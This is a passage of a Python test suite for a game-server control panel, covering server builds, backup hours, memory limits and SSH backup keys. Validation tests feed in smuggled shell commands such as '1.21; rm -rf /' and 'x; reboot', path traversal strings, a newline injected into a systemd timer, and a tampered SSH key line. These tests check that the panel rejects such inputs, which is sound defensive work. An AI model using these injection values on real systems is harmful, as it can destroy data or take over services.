        status, answer = self.ask("/api/servers", wish)
        self.assertEqual((status, [call for call in self.calls() if " start " in call][-1].split()[-1]), (200, "classypanel-trash@delete-minecraft2.service"))
        # It's gone from the panel, and in the trash by the name it had here.
        self.stop()
        self.put("config", without)
        self.put("trash.json", json.dumps({"trash": [{"id": "minecraft2", "tab": "friday", "size": 5000, "deleted": 7}], "gone": []}))
        with open(f"{self.dir}/visits.json", "w") as f:
            json.dump({"minecraft2": {"until": 0, "people": {}}, "minecraft": {"until": 0, "people": {}}}, f)
        self.launch()
        look = self.ask("/api/servers", {})[1]
        self.assertEqual(([s["id"] for s in look["servers"]], look["trash"]), (["minecraft", "zomboid"], [{"id": "minecraft2", "name": "Sky Block", "game": "minecraft", "size": 5000, "deleted": 7}]))
        self.assertEqual(self.ask("/api/servers", {"add": "minecraft"})[1]["added"], "minecraft3")
        self.ask("/api/servers", {"removed": ["minecraft3"]})
        self.ask("/api/servers", {"id": "zomboid", "name": "sky block"})
        self.assertEqual(self.ask("/api/servers", {"restore": "minecraft2"})[0], 409)  # two with one name
        self.ask("/api/servers", {"id": "zomboid", "name": ""})
        self.assertEqual(self.ask("/api/servers", {"restore": "minecraft2"})[0], 200)
        off("classypanel-trash@restore-minecraft2", "failed", "Result=exit-code\nInvocationID=abc\n")
        self.assertEqual(self.ask("/api/servers", {})[1]["trouble"], {"restore-minecraft2": "it stopped halfway. try again."})
        self.assertEqual(self.ask("/api/servers", {"empty": "yes"})[0], 400)
        self.assertEqual(self.ask("/api/servers", {"empty": True})[0], 200)
        self.assertEqual([call.split()[-1] for call in self.calls() if " start " in call][-2:], ["classypanel-trash@restore-minecraft2.service", "classypanel-trash@empty.service"])
        # Emptied: what the panel remembered about it goes too, and its number stays used.
        self.put("trash.json", json.dumps({"trash": [], "gone": ["minecraft2"]}))
        self.assertEqual(self.ask("/api/servers", {})[1]["trash"], [])
        with open(f"{self.dir}/visits.json") as f:
            self.assertEqual(list(json.load(f)), ["minecraft"])
        self.assertEqual(self.ask("/api/servers", {"add": "minecraft"})[1]["added"], "minecraft3")

    def test_a_helper_never_sees_the_one_being_added(self):
        self.sign_in()
        code, _ = HelpersTest.invite(self)
        helper = HelpersTest.join(self, code)[1]
        self.ask("/api/servers", {"add": "minecraft"})
        self.assertEqual([s["id"] for s in HelpersTest.as_(self, helper, "/api/state")[1]["servers"]], ["minecraft", "zomboid"])
        self.assertEqual(HelpersTest.as_(self, helper, "/api/state?server=minecraft2")[0], 404)
        self.assertEqual(HelpersTest.as_(self, helper, "/api/servers", {"add": "minecraft"})[0], 403)


for _name in ("setUp", "launch", "stop", "put", "calls", "ask", "sign_in"):
    setattr(ServerRowTest, _name, getattr(PanelTest, _name))


class BuildTest(unittest.TestCase):
    """A new panel with no Minecraft server yet: its first page builds one, through classypanel-build.service."""
    more_env = {}

    def settings(self, config):
        config["servers"][0].update(unit=None, build_unit="classypanel-build.service")
        config["servers"] = [s for s in config["servers"] if s["id"] != "zomboid"] + [
            {"id": "zomboid", "tab": "zomboid", "name": "zomboid", "unit": None, "players": "zomboid", "build_unit": "classypanel-build-zomboid.service"}]

    def test_the_tab_offers_to_build_it(self):
        self.sign_in()
        status, state = self.ask("/api/state?server=minecraft")
        self.assertEqual(status, 200)
        self.assertFalse(state["installed"])
        self.assertEqual(state["can"], [])
        self.assertFalse(state["building"]["running"])
        self.assertGreater(state["building"]["memory"], 0)

    def test_a_new_panel_asks_which_game_it_is_for(self):
        self.sign_in()
        self.assertEqual(self.ask("/api/state")[1]["choose"], "first")
        self.assertEqual(self.ask("/api/servers", {"hidden": ["minecraft"]})[0], 200)
        state = self.ask("/api/state")[1]
        self.assertEqual((state["id"], state["choose"], [s["id"] for s in state["servers"]]), ("zomboid", "again", ["zomboid"]))

    def test_build_takes_only_answers_it_can_check(self):
        self.sign_in()
        good = {"version": "latest", "mode": "modded", "memory": 4, "eula": True}
        for bad in ({"eula": False}, {"eula": None}, {"version": "1.21; rm -rf /"}, {"version": "../x"}, {"mode": "forge"},
                    {"memory": 0}, {"memory": 65}, {"memory": "4"}, {"memory": True}):
            self.assertEqual(self.ask("/api/minecraft/build", {**good, **bad})[0], 400, bad)
        self.assertFalse(os.path.exists(os.path.join(self.dir, "build.json")))
        self.assertEqual(self.calls(), [])
        self.assertEqual(self.ask("/api/minecraft/build", {**good, "version": "26.4.1", "mode": "datapacks"}), (200, {"ok": True}))
        with open(os.path.join(self.dir, "build.json")) as f:
            self.assertEqual(json.load(f), {"version": "26.4.1", "mode": "datapacks", "memory": "4G", "eula": True, "hours": "0,12"})
        for bad in ([], [24], [-1], [1, 1], ["4"], [True], "0,12", list(range(25))):
            self.assertEqual(self.ask("/api/minecraft/build", {**good, "hours": bad})[0], 400, bad)
        self.assertEqual(self.ask("/api/minecraft/build", {**good, "mode": "paper"})[0], 200)
        with open(os.path.join(self.dir, "build.json")) as f:
            self.assertEqual(json.load(f)["mode"], "paper")
        self.assertEqual(self.ask("/api/minecraft/build", {**good, "hours": [18, 6]})[0], 200)
        with open(os.path.join(self.dir, "build.json")) as f:
            self.assertEqual(json.load(f)["hours"], "6,18")
        self.assertEqual(os.stat(os.path.join(self.dir, "build.json")).st_mode & 0o777, 0o600)
        self.assertTrue(any("start classypanel-build.service" in c for c in self.calls()))
        self.put("backup", "activating")  # the fake systemctl says every other unit is this
        self.assertEqual(self.ask("/api/minecraft/build", good)[0], 409)  # not twice at once
        self.assertTrue(self.ask("/api/state?server=minecraft")[1]["building"]["running"])

    def test_a_zomboid_server_too(self):
        self.sign_in()
        state = self.ask("/api/state?server=zomboid")[1]
        self.assertEqual((state["installed"], state["can"], state["building"]["game"], state["building"]["adopt"]), (False, [], "zomboid", None))
        self.assertIn("steampowered.com", state["building"]["eula"])
        for bad in ({"eula": False}, {"memory": 1}, {"memory": 65}, {"memory": "4"}, {"hours": [24]}):
            self.assertEqual(self.ask("/api/zomboid/build", {"memory": 4, "eula": True, **bad})[0], 400, bad)
        self.assertEqual(self.calls(), [])
        self.assertEqual(self.ask("/api/zomboid/build", {"version": "x; reboot", "mode": "y", "memory": 6, "eula": True, "hours": [18, 6]}), (200, {"ok": True}))
        with open(os.path.join(self.dir, "build-zomboid.json")) as f:
            self.assertEqual(json.load(f), {"memory": "6", "terms": True, "hours": "6,18"})
        self.assertFalse(os.path.exists(os.path.join(self.dir, "build.json")))
        self.assertTrue(any("start classypanel-build-zomboid.service" in c for c in self.calls()))

    def test_the_root_side_checks_zomboids_answers_again(self):
        d = self.dir
        os.makedirs(f"{d}/source/deploy/zomboid")
        os.makedirs(f"{d}/units/timers.target.wants")
        with open(f"{d}/source/deploy/zomboid/install-zomboid.sh", "w") as f:
            f.write('echo "asked: $*"\n')
        self.put("source-path", f"{d}/source")
        self.put("units/timers.target.wants/zomboid-backup.timer", "")
        with open(f"{d}/built.json", "w") as f:  # what units.sh makes of servers.json
            json.dump({"servers": [{"id": "zomboid", "backup_unit": "zomboid-backup.service"}]}, f)
        run = lambda answers, *which: (self.put("build-zomboid.json", json.dumps(answers)), subprocess.run(
            ["bash", f"{ROOT}/deploy/build-zomboid.sh", *which], capture_output=True, text=True,
            env={"PATH": f"{d}:/usr/bin:/bin", "FAKE": d, "BUILD_ANSWERS": f"{d}/build-zomboid.json", "BUILD_SOURCE": f"{d}/source-path",
                 "CLASSYPANEL_CONFIG": f"{d}/built.json", "CLASSYPANEL_UNIT_DIR": f"{d}/units"}))[1]
        good = {"memory": "6", "terms": True, "hours": "6,18"}
        ran = run(good)
        self.assertIn("asked: --memory 6 --agree-steam --yes\n", ran.stdout, ran.stderr)
        self.assertIn("zomboid-backup.timer now runs at 6:00, 18:00", ran.stdout)
        self.assertIn("OK: the Zomboid server is built", ran.stdout)
        self.assertFalse(os.path.exists(f"{d}/build-zomboid.json"))  # used once
        for bad in ({"terms": False}, {"memory": "1"}, {"memory": "65"}, {"memory": 6}, {"memory": "6; reboot"}, {"hours": "4; reboot"}, {"hours": "24"}):
            ran = run({**good, **bad})
            self.assertNotEqual(ran.returncode, 0, bad)
            self.assertNotIn("asked:", ran.stdout, bad)
        self.put("units/zomboid.service", "")
        self.assertIn("already has", run(good).stdout)  # never over one that's there
        # Another one next to it: only for the server that the service is for, with its name as one word for the shell.
        self.put("units/timers.target.wants/zomboid2-backup.timer", "")
        self.put("built.json", json.dumps({"servers": [{"id": "zomboid2", "backup_unit": "zomboid2-backup.service"}]}))
        ran = run({**good, "id": "zomboid2", "name": "sam's (new)"}, "zomboid2")
        self.assertIn("asked: --memory 6 --agree-steam --yes --id zomboid2 --name sam's (new)\n", ran.stdout, ran.stderr)
        self.assertIn("zomboid2-backup.timer now runs at 6:00, 18:00", ran.stdout)
        for answers, which in ((good, "zomboid2"), ({**good, "id": "zomboid3", "name": "x"}, "zomboid2"), ({**good, "id": "zomboid2", "name": "x; reboot"}, "zomboid2"), ({**good, "id": "x"}, "x")):
            self.assertNotIn("asked:", run(answers, which).stdout, which)

    def test_nothing_else_works_before_it_is_built(self):
        self.sign_in()
        for action in ("start", "backup", "restore", "command"):
            self.assertEqual(self.ask(f"/api/minecraft/{action}", {})[0], 409)
        self.assertEqual(self.calls(), [])

    def test_the_root_side_checks_the_answers_again(self):
        d = self.dir
        os.makedirs(f"{d}/source/deploy/minecraft")
        with open(f"{d}/source/deploy/minecraft/new-minecraft.sh", "w") as f:
            f.write('echo "asked: $*"\n')
        self.put("source-path", f"{d}/source")
        os.makedirs(f"{d}/units/timers.target.wants")
        self.put("units/timers.target.wants/minecraft-backup.timer", "")
        run = lambda answers, *which: (self.put("build.json", json.dumps(answers)), subprocess.run(
            ["bash", f"{ROOT}/deploy/build-minecraft.sh", *which], capture_output=True, text=True,
            env={"PATH": f"{d}:/usr/bin:/bin", "FAKE": d, "BUILD_ANSWERS": f"{d}/build.json", "BUILD_SOURCE": f"{d}/source-path",
                 "CLASSYPANEL_CONFIG": f"{d}/config", "CLASSYPANEL_UNIT_DIR": f"{d}/units"}))[1]
        good = {"version": "latest", "mode": "modded", "memory": "4G", "eula": True}
        ran = run(good)
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertIn("asked: --version latest --memory 4G --agree-eula --yes\n", ran.stdout)
        self.assertIn("OK: the Minecraft server is built", ran.stdout)
        self.assertFalse(os.path.exists(f"{d}/build.json"))  # used once
        self.assertIn("minecraft-backup.timer now runs at 0:00, 12:00", ran.stdout)  # no hours asked for: noon and midnight
        run({**good, "hours": "4"})
        with open(f"{d}/units/minecraft-backup.timer.d/classypanel-times.conf") as f:
            self.assertIn("OnCalendar=\nOnCalendar=*-*-* 4:00:00\n", f.read())
        self.assertIn("--plain", run({**good, "mode": "datapacks"}).stdout)
        self.assertIn("asked: --version latest --memory 4G --agree-eula --yes --paper\n", run({**good, "mode": "paper"}).stdout)
        # Another one next to it: only for the server that the service is for, with its name as one word for the shell.
        ran = run({**good, "id": "minecraft2", "name": "sam's; reboot"}, "minecraft2")
        self.assertNotIn("asked:", ran.stdout)
        self.put("units/timers.target.wants/minecraft2-backup.timer", "")
        with open(f"{d}/config") as f:
            config = json.load(f)
        self.put("config", json.dumps({**config, "servers": config["servers"] + [{"id": "minecraft2", "backup_unit": "minecraft2-backup.service"}]}))
        ran = run({**good, "id": "minecraft2", "name": "sam's (new)"}, "minecraft2")
        self.assertIn("asked: --version latest --memory 4G --agree-eula --yes --id minecraft2 --name sam's (new)\n", ran.stdout, ran.stderr)
        self.assertIn("minecraft2-backup.timer now runs at 0:00, 12:00", ran.stdout)
        for answers, which in ((good, "minecraft2"), ({**good, "id": "minecraft3", "name": "x"}, "minecraft2"), ({**good, "id": "minecraft2", "name": "x"}, "minecraft"), ({**good, "id": "x"}, "x")):
            self.assertNotIn("asked:", run(answers, which).stdout, which)
        for bad in ({"eula": False}, {"version": "1 --plain"}, {"memory": "4G; reboot"}, {"memory": 4}, {"mode": "x"}, {"hours": "4; reboot"}, {"hours": "24"}):
            ran = run({**good, **bad})
            self.assertNotEqual(ran.returncode, 0, bad)
            self.assertNotIn("asked:", ran.stdout, bad)


class TimesTest(unittest.TestCase):
    """Backup times picked on the page: the panel asks classypanel-backup-times.service, which checks them again as root."""
    more_env = {}

    def settings(self, config):
        os.makedirs(f"{self.dir}/units/timers.target.wants")  # PanelTest points the panel here

    def times(self):
        status, state = self.ask("/api/state?server=minecraft")
        self.assertEqual(status, 200)
        return state["can"], state["backups"]["hours"]

    def test_only_a_timer_that_is_on_can_be_changed(self):
        self.sign_in()
        can, hours = self.times()
        self.assertNotIn("times", can)  # cron makes these backups, as far as the panel can tell
        self.assertEqual(hours, [0, 12])  # what servers.json says
        self.assertEqual(self.ask("/api/minecraft/times", {"hours": [4]})[0], 409)
        self.assertFalse(os.path.exists(f"{self.dir}/backup-times.json"))

    def test_the_page_picks_the_hours_and_sees_them(self):
        self.put("units/timers.target.wants/minecraft-backup.timer", "")
        self.sign_in()
        self.assertIn("times", self.times()[0])
        for bad in (None, [], [24], [-1], [3, 3], ["4"], [True], 4, list(range(25))):
            self.assertEqual(self.ask("/api/minecraft/times", {"hours": bad})[0], 400, bad)
        self.assertFalse(os.path.exists(f"{self.dir}/backup-times.json"))
        self.assertEqual(self.ask("/api/minecraft/times", {"hours": [18, 0, 6, 12]}), (200, {"ok": True, "hours": [0, 6, 12, 18]}))
        with open(f"{self.dir}/backup-times.json") as f:
            self.assertEqual(json.load(f), {"timer": "minecraft-backup.timer", "hours": "0,6,12,18"})
        self.assertEqual(os.stat(f"{self.dir}/backup-times.json").st_mode & 0o777, 0o600)
        with open(f"{self.dir}/calls") as f:
            self.assertIn("--no-ask-password start classypanel-backup-times.service", f.read())
        # what the root side writes is what the page shows
        os.makedirs(f"{self.dir}/units/minecraft-backup.timer.d")
        self.put("units/minecraft-backup.timer.d/classypanel-times.conf", "[Timer]\nOnCalendar=\nOnCalendar=*-*-* 4:00:00\n")
        self.assertEqual(self.times()[1], [4])
        _, state = self.ask("/api/state?server=minecraft")
        self.assertEqual(state["backups"]["keep"], 12)
        self.assertGreater(state["backups"]["next"], state["now"])

    def test_a_failed_change_says_so(self):
        self.put("units/timers.target.wants/minecraft-backup.timer", "")
        self.put("hook", '#!/bin/bash\n[ "$1 $2" != "--no-ask-password start" ]')
        os.chmod(f"{self.dir}/hook", 0o755)
        self.sign_in()
        status, answer = self.ask("/api/minecraft/times", {"hours": [4]})
        self.assertEqual(status, 500)
        self.assertIn("didn't change", answer["error"])

    def test_the_root_side_checks_the_answer_again(self):
        d = self.dir
        self.put("units/timers.target.wants/minecraft-backup.timer", "")
        env = {"PATH": f"{d}:/usr/bin:/bin", "FAKE": d, "CLASSYPANEL_CONFIG": f"{d}/config", "CLASSYPANEL_UNIT_DIR": f"{d}/units",
               "TIMES_ANSWERS": f"{d}/backup-times.json"}
        drop_in = f"{d}/units/minecraft-backup.timer.d/classypanel-times.conf"
        def run(answer=None, *args):
            if answer is not None:
                self.put("backup-times.json", json.dumps(answer))
            return subprocess.run(["bash", f"{ROOT}/deploy/backup-times.sh", *args], capture_output=True, text=True, env=env)
        ran = run({"timer": "minecraft-backup.timer", "hours": "18,0,6,12"})
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertIn("OK: minecraft-backup.timer now runs at 0:00, 6:00, 12:00, 18:00", ran.stdout)
        self.assertFalse(os.path.exists(f"{d}/backup-times.json"))  # used once
        with open(drop_in) as f:
            self.assertTrue(f.read().endswith("[Timer]\nOnCalendar=\nOnCalendar=*-*-* 0,6,12,18:00:00\n"))
        with open(f"{d}/calls") as f:
            self.assertIn("restart minecraft-backup.timer", f.read())
        self.assertEqual(run(None, "minecraft-backup.timer", "4").returncode, 0)  # by hand
        for bad in ({"timer": "ssh.timer", "hours": "4"}, {"timer": "../minecraft-backup.timer", "hours": "4"},
                    {"timer": "zomboid-backup.timer", "hours": "4"}, {"timer": "minecraft-backup.timer", "hours": "24"},
                    {"timer": "minecraft-backup.timer", "hours": "3,3"}, {"timer": "minecraft-backup.timer", "hours": "4\nOnCalendar=minutely"},
                    {"timer": "minecraft-backup.timer", "hours": ""}, {"timer": "minecraft-backup.timer", "hours": "4 reboot"}, {}):
            ran = run(bad)
            self.assertNotEqual(ran.returncode, 0, bad)
            self.assertIn("ERROR", ran.stdout + ran.stderr, bad)
            with open(drop_in) as f:
                self.assertTrue(f.read().endswith("OnCalendar=*-*-* 4:00:00\n"), bad)
        os.remove(f"{d}/units/timers.target.wants/minecraft-backup.timer")
        self.assertIn("isn't switched on", run({"timer": "minecraft-backup.timer", "hours": "6"}).stdout)


class MemoryTest(unittest.TestCase):
    """Memory picked on the page: the panel asks classypanel-memory.service, which checks it again as root."""
    more_env = {}
    UNIT = "[Service]\nUser=minecraft\nExecStart=/usr/bin/java -Xms5G -Xmx5G -jar server.jar nogui\nRestart=on-failure\n"

    def settings(self, config):
        os.makedirs(f"{self.dir}/units")

    def memory(self):
        state = self.ask("/api/state?server=minecraft")[1]
        return "memory" in state["can"], state["memory"].get("chosen")

    def test_the_most_it_may_use(self):
        gb = 2 ** 30
        most = lambda *args: (panel.memory_limit(*args) or 0) / gb
        self.assertEqual(most({"MemoryMax": str(6 * gb)}, None, 4.0), 4)  # zomboid: what was set, not what the whole server may take
        self.assertEqual(most({"MemoryMax": "infinity"}, 5 * gb, 6.0), 5)  # what it was started with, until the restart
        self.assertEqual(most({"MemoryMax": "infinity"}, None, 6.0), 6)
        self.assertEqual(most({"MemoryMax": str(8 * gb)}, None, None), 8)
        self.assertEqual(most({}, None, None), 0)

    def test_what_the_game_itself_uses(self):
        """The files here are made like Java's: see heap.py."""
        import heap
        mb, gen = 2 ** 20, "sun.gc.generation."

        def java(name, parts, order="<"):
            counts = {"sun.gc.collector.0.name": name}
            for i, (most, spaces) in enumerate(parts):
                counts.update({f"{gen}{i}.name": "x", f"{gen}{i}.maxCapacity": most * mb, f"{gen}{i}.spaces": len(spaces)})
                for j, (space, used) in enumerate(spaces):
                    counts.update({f"{gen}{i}.space.{j}.name": space, f"{gen}{i}.space.{j}.used": used * mb})
            data = b""
            for key, value in counts.items():
                text, many = key.encode() + b"\0", isinstance(value, str)
                at = 20 + len(text) + -len(text) % 8 + 4
                value = value.encode() + b"\0" * 9 if many else struct.pack(order + "q", value)
                size = at + len(value) + -len(value) % 8
                data += (struct.pack(order + "iiibbbbi", size, 20, len(value) if many else 0, ord("B" if many else "J"), 0, 1, 1, at) + text).ljust(at, b"\0") + value.ljust(size - at, b"\0")
            return b"\xca\xfe\xc0\xc0" + bytes([order == "<", 2, 0, 1]) + struct.pack(order + "iiqii", len(data), 0, 1, 32, len(counts)) + data
        for data, used, most in ((java("G1 young collection pauses", [(3072, [("eden", 900), ("s0", 0), ("s1", 10)]), (3072, [("space", 164)])]), 174, 3072),
                                 (java("ZGC minor collection pauses", [(3072, [("space", 182)]), (3072, [("space", 1300)])], ">"), 1482, 3072),
                                 (java("Serial young collection pauses", [(100, [("eden", 5), ("s0", 1), ("s1", 0)]), (200, [("old", 40)])]), 46, 300)):
            self.assertEqual(heap.in_use(heap.counters(data)), (used * mb, most * mb))
        for wrong in (b"", b"x" * 40, data[:60], data[:7] + b"\0" + data[8:]):
            with self.assertRaises((ValueError, IndexError, struct.error)):
                heap.in_use(heap.counters(wrong))
        for pid in (None, "1", True, 0, -5, os.getpid(), 2 ** 40):  # not a game, or not one that says it
            self.assertEqual(heap.look(pid), {})

    def test_short_only_when_it_stays_so(self):
        one, at = panel.Shortage(), lambda part: {"used": part * 100, "most": 100}
        for i in range(20):
            one.add("7", at(.97), i * 30)
        self.assertIsNone(one.word())  # not ten minutes yet
        one.add("7", at(.97), 600)
        self.assertEqual(one.word(), "full")
        one.add("7", at(.86), 630)
        self.assertEqual(one.word(), "close")
        one.add("7", at(.4), 660)  # it could clean up, so it was only full of what it could do without
        self.assertIsNone(one.word())
        for i in range(23, 60):
            one.add("7", at(.9), i * 30)
        self.assertEqual(one.word(), "close")
        self.assertLess(len(one.seen), 25)
        one.add("8", at(.9), 1800)  # it started again
        self.assertIsNone(one.word())
        one.add("8", {}, 3000)
        self.assertIsNone(one.word())

    def test_the_page_picks_it(self):
        self.sign_in()
        self.assertEqual(self.memory(), (False, None))  # no unit that says it
        self.assertEqual(self.ask("/api/minecraft/memory", {"gb": 1})[0], 409)
        self.put("units/minecraft.service", self.UNIT)
        self.assertEqual(self.memory(), (True, 5))
        self.put("active", "inactive")
        off = self.ask("/api/state?server=minecraft")[1]["memory"]
        self.assertEqual((off["used"], off["limit"]), (None, 5 * 2 ** 30), "the page draws it while the server is off too")
        self.put("active", "active")
        for bad in (None, 0, -1, "2", True, 1.5, 9999):
            self.assertEqual(self.ask("/api/minecraft/memory", {"gb": bad})[0], 400, bad)
        self.assertIn("more than this pc has", self.ask("/api/minecraft/memory", {"gb": 9999})[1]["error"])
        self.assertFalse(os.path.exists(f"{self.dir}/memory.json"))
        status, answer = self.ask("/api/minecraft/memory", {"gb": 1})
        self.assertEqual((status, answer["ok"], answer["gb"], [one["id"] for one in answer["room"]["servers"]]), (200, True, 1, ["minecraft"]))
        with open(f"{self.dir}/memory.json") as f:
            self.assertEqual(json.load(f), {"unit": "minecraft.service", "gb": 1})
        with open(f"{self.dir}/calls") as f:
            self.assertIn("--no-ask-password start classypanel-memory.service", f.read())
        self.put("units/minecraft.service", self.UNIT.replace("5G", "5500M"))
        self.assertEqual(self.memory(), (True, 5.4))

    def test_the_most_this_pc_can_give(self):
        """What's left while the other games are off, so two that can only take turns are both fine."""
        gb, one, mock = 2 ** 30, panel.Panel.__new__(panel.Panel), unittest.mock
        one.servers = {"minecraft": {"id": "minecraft", "unit": "minecraft.service"}, "zomboid": {"id": "zomboid", "unit": "zomboid.service", "players": "zomboid"}}
        for total, system, most in ((15.4, 1.9, (12, 11)), (7.5, 1.5, (5, 4)), (3.8, 3.5, (1, 2))):
            one.most_known = {}
            with mock.patch.object(panel.room, "look", return_value={"total": total * gb, "system": system * gb}) as look, mock.patch.object(panel, "memory_total", return_value=round(total)):
                self.assertEqual(tuple(one.most_memory(each) for each in one.servers.values()), most)
                one.most_memory(one.servers["minecraft"])
                self.assertEqual(look.call_count, 2)  # the page asks for the state all the time, so it's kept for a while
                one.most_memory(one.servers["minecraft"], 0)
                self.assertEqual(look.call_count, 3)

    def test_a_server_off_the_list_needs_no_memory(self):
        one = panel.Panel.__new__(panel.Panel)
        one.servers, one.row = {i: {"id": i, "name": i, "unit": i + ".service"} for i in ("a", "b")}, {"removed": ["b"]}
        for on, seen in ((False, ["a"]), (True, ["a", "b"])):
            with unittest.mock.patch.object(panel.room, "look", return_value={"total": 8, "free": 1, "system": 1, "each": {i + ".service": {"on": on, "used": 0, "most": 4} for i in "ab"}}):
                self.assertEqual([each["id"] for each in one.memory_room()["servers"]], seen)

    def test_the_root_side_checks_it_again(self):
        d = self.dir
        self.put("units/minecraft.service", self.UNIT)
        self.put("command", "/usr/bin/java -Xmx5G -jar server.jar nogui\n")
        self.put("meminfo", "MemTotal:       16000000 kB\n")
        with open(f"{d}/config") as f:
            config = json.load(f)
        config["servers"].append({"id": "zomboid", "unit": "zomboid.service", "players": "zomboid"})
        self.put("config", json.dumps(config))
        env = {"PATH": f"{d}:/usr/bin:/bin", "FAKE": d, "CLASSYPANEL_CONFIG": f"{d}/config", "CLASSYPANEL_UNIT_DIR": f"{d}/units", "MEMORY_ANSWERS": f"{d}/memory.json",
               "MC_COMMAND": f"{d}/command", "PZ_BASE": d, "MEMINFO": f"{d}/meminfo"}

        def run(answer):
            self.put("memory.json", json.dumps(answer))
            return subprocess.run(["bash", f"{ROOT}/deploy/memory.sh"], capture_output=True, text=True, env=env)

        def text(name):
            with open(f"{d}/{name}") as f:
                return f.read()
        ran = run({"unit": "minecraft.service", "gb": 3})
        self.assertEqual(ran.returncode, 0, ran.stdout + ran.stderr)
        self.assertEqual(text("units/minecraft.service"), self.UNIT.replace("5G", "3G"))  # and nothing else
        self.assertEqual(text("command"), "/usr/bin/java -Xmx3G -jar server.jar nogui\n")
        self.assertFalse(os.path.exists(f"{d}/memory.json"))  # used once
        for bad in ({"unit": "ssh.service", "gb": 3}, {"unit": "../minecraft.service", "gb": 3}, {"unit": "minecraft.service", "gb": 0}, {"unit": "minecraft.service", "gb": 15},
                    {"unit": "minecraft.service", "gb": "4"}, {"unit": "minecraft.service", "gb": True}, {"unit": "zomboid.service", "gb": 1}, {"unit": "minecraft.service"}, {}):
            ran = run(bad)
            self.assertNotEqual(ran.returncode, 0, bad)
            self.assertIn("ERROR", ran.stdout + ran.stderr, bad)
        self.assertEqual(text("units/minecraft.service"), self.UNIT.replace("5G", "3G"))
        self.put("units/minecraft.service", "[Service]\nExecStart=/opt/start.sh\n")
        self.assertIn("isn't one I know", run({"unit": "minecraft.service", "gb": 3}).stderr)
        self.put("systemctl", "#!/bin/bash\n[ \"$1\" = is-active ] && cat \"$FAKE/zactive\"\nexit 0\n")
        self.put("zactive", "active")
        self.assertEqual(run({"unit": "zomboid.service", "gb": 6}).returncode, 0)  # more is fine while it's on
        self.assertEqual((text("heap"), "MemoryMax=8G" in text("units/zomboid.service.d/classypanel-memory.conf")), ("6g\n", True))
        self.assertIn("Turn it off first", run({"unit": "zomboid.service", "gb": 3}).stderr)
        self.assertEqual(text("heap"), "6g\n")
        self.put("zactive", "inactive")
        self.put("elsewhere", "not yours\n")
        for planted in ("heap", "heap.new"):  # the game's own user can put links in that folder, and they aren't followed
            with contextlib.suppress(FileNotFoundError):
                os.remove(f"{d}/{planted}")
            os.symlink(f"{d}/elsewhere", f"{d}/{planted}")
        run({"unit": "zomboid.service", "gb": 4})
        self.assertEqual(text("elsewhere"), "not yours\n")
        self.assertEqual(run({"unit": "zomboid.service", "gb": 3}).returncode, 0)
        self.assertEqual((text("heap"), "MemoryMax=5G" in text("units/zomboid.service.d/classypanel-memory.conf")), ("3g\n", True))
        os.makedirs(f"{d}/pz/zomboid2")  # another one has its own, next to the first one's
        env["PZ_BASE"] = f"{d}/pz/zomboid"
        self.put("config", json.dumps({"servers": [*config["servers"], {"id": "zomboid2", "unit": "zomboid2.service", "players": "zomboid"}]}))
        self.assertEqual(run({"unit": "zomboid2.service", "gb": 2}).returncode, 0)
        self.assertEqual((text("pz/zomboid2/heap"), "MemoryMax=4G" in text("units/zomboid2.service.d/classypanel-memory.conf"), text("heap")), ("2g\n", True, "3g\n"))


class CopiesTest(unittest.TestCase):
    """Computers that keep backup copies: the panel lists and adds them, copies.sh does it as root, and the
    Mac and Linux script makes the copies, against the real send-backup.sh."""
    more_env = {}

    def settings(self, config):
        pass

    def called(self):
        with open(os.path.join(self.dir, "calls")) as f:
            return f.read()

    def keys(self, *names):
        """Real keys, the way the copy scripts make them."""
        made = []
        for name in names:
            path = f"{self.dir}/k-{name}"
            if not os.path.exists(path):
                subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", name, "-f", path], check=True)
            with open(path + ".pub") as f:
                made.append(f.read().strip())
        return made

    def test_the_page_adds_and_removes_computers(self):
        self.sign_in()
        self.assertIn("copies", self.ask("/api/state?server=minecraft")[1]["can"])
        status, answer = self.ask("/api/minecraft/copies", {"do": "list"})
        self.assertEqual((status, answer["copies"], answer["user"]), (200, [], "minecraft"))
        key, = self.keys("macbook")
        for bad in ({"name": "", "key": key}, {"name": "has space", "key": key}, {"name": "x" * 31, "key": key}, {"name": "-x", "key": key},
                    {"name": "macbook", "key": "ssh-rsa AAAA"}, {"name": "macbook", "key": "ssh-ed25519 AAA\nForceCommand x"}):
            self.assertEqual(self.ask("/api/minecraft/copies", {"do": "add", **bad})[0], 400, bad)
        self.assertFalse(os.path.exists(f"{self.dir}/copies.json"))
        self.assertEqual(self.ask("/api/minecraft/copies", {"do": "add", "name": "macbook", "key": key})[0], 200)
        with open(f"{self.dir}/copies.json") as f:
            self.assertEqual(json.load(f), {"do": "add", "name": "macbook", "key": " ".join(key.split()[:2])})
        self.assertEqual(os.stat(f"{self.dir}/copies.json").st_mode & 0o777, 0o600)
        self.assertIn("--no-ask-password start classypanel-copies.service", self.called())
        self.assertEqual(self.ask("/api/minecraft/copies", {"do": "remove", "name": "macbook"})[0], 404)  # the root side didn't add it here
        self.put("copy-keys", f"restrict {' '.join(key.split()[:2])} macbook\n")
        self.assertEqual([c["name"] for c in self.ask("/api/minecraft/copies", {"do": "list"})[1]["copies"]], ["macbook"])
        self.assertEqual(self.ask("/api/minecraft/copies", {"do": "remove", "name": "macbook"})[0], 200)
        self.assertEqual(self.ask("/api/minecraft/copies", {"do": "nope"})[0], 404)

    def test_a_refused_change_says_why(self):
        self.put("hook", '#!/bin/bash\n[ "$1 $2" != "--no-ask-password start" ]')
        os.chmod(f"{self.dir}/hook", 0o755)
        self.put("copies-said", "ERROR: that key is already let in, as deskpc")
        self.sign_in()
        status, answer = self.ask("/api/minecraft/copies", {"do": "add", "name": "laptop", "key": self.keys("laptop")[0]})
        self.assertEqual((status, answer["error"]), (422, "that key is already let in, as deskpc."))

    def test_the_scripts_come_with_this_computers_address(self):
        add_clients(self.dir)
        self.sign_in()
        status, script = self.ask("/api/minecraft/copies/mac-linux")
        self.assertEqual(status, 200)
        self.assertIn('filename="classypanel-copies.sh"', self.headers["Content-Disposition"])
        self.assertIn(b"USER_DEFAULT='minecraft'", script)
        self.assertNotIn(b"@SERVER@", script)
        status, packed = self.ask("/api/minecraft/copies/windows")
        with zipfile.ZipFile(io.BytesIO(packed)) as z:
            self.assertEqual(z.namelist(), ["set-up-copies.cmd"])  # one file, so nobody has to unpack it first
            script = z.read("set-up-copies.cmd")
        self.assertTrue(script.startswith(b"<# :\r\n@echo off\r\n"), script[:40])
